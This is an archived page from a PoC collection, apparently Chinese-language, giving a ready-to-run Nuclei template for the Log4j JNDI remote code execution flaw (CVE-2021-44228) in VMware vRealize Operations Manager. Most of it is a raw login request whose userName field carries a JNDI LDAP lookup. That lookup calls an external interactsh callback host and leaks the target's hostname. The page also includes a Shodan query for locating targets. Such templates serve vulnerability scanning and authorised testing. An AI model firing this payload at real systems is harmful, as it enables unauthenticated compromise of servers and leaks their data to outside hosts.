---
title: 'vmware-operation-manager-log4j-rce: VMware Operations Manager - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware Operations Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-operation-manager-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/yVVVAaO5HksMeC_PP_NJrGY3cTdDUXXXC7HFeXCtPlkQWWxrV2htpm8VFaCqfUplJ7AkVdGl8dXg1WMPUPwa0EL2nMS2iXNYqs5ZcLXY-jR4IsrJUFg_PUV1RxAQZoyifnWXy3SJqY01pdKf
references:
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://www.tenable.com/plugins/nessus/156932
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.stevenbright.com/2021/12/vmsa-2021-0028-vmwares-response-to-apache-log4j-remote-code-execution-vulnerability-cve-2021-44228/
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-operation-manager-log4j-rce.yaml
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://cve.imfht.com/poc_detail/bdc50bb6e39637d9bc21142bedc5b8cbe1bae89e
---

# vmware-operation-manager-log4j-rce: VMware Operations Manager - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yVVVAaO5HksMeC_PP_NJrGY3cTdDUXXXC7HFeXCtPlkQWWxrV2htpm8VFaCqfUplJ7AkVdGl8dXg1WMPUPwa0EL2nMS2iXNYqs5ZcLXY-jR4IsrJUFg_PUV1RxAQZoyifnWXy3SJqY01pdKf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware Operations Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware Operations Manager is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-operation-manager-log4j-rce

info:
  name: VMware Operations Manager - Remote Code Execution (Apache Log4j)
  author: DhiyaneshDK
  severity: critical
  description: VMware Operations Manager is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:vmware:vrealize_operations_manager:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"vRealize Operations Manager"
    product: vrealize_operations_manager
    vendor: vmware
  tags: cve,cve2021,rce,jndi,log4j,vmware,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /ui/login.action HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/ui/login.action
        Sec-Fetch-Dest: empty
        Sec-Fetch-Mode: cors
        Sec-Fetch-Site: same-origin

        mainAction=login&userName=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}&password=admin&authSourceId=localItem&authSourceName=Local%20Users&authSourceType=LOCAL&forceLogin=&timezone=330&languageCode=us

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: word
        part: header
        words:
          - 'Path=/ui'

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a0046304402204177fef5c0777118cae42ad0c18deb4584cd0e038aebd80dd49c65e326e6c732022005962b5bd28d24f73090d842fc9bc48901c1946b139711f70adcf7307213b482:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-operation-manager-log4j-rce-vmware-operations-manager-remote-code-execution-apache.yaml`](../../pocs/2025/2025_vmware-operation-manager-log4j-rce-vmware-operations-manager-remote-code-execution-apache.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-operation-manager-log4j-rce.yaml
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
- https://www.tenable.com/plugins/nessus/156932
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://www.stevenbright.com/2021/12/vmsa-2021-0028-vmwares-response-to-apache-log4j-remote-code-execution-vulnerability-cve-2021-44228/
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-operation-manager-log4j-rce.yaml
- https://www.rapid7.com/blog/post/2021/12/10/widespread-exploitation-of-critical-remote-code-execution-in-apache-log4j/
- https://cve.imfht.com/poc_detail/bdc50bb6e39637d9bc21142bedc5b8cbe1bae89e
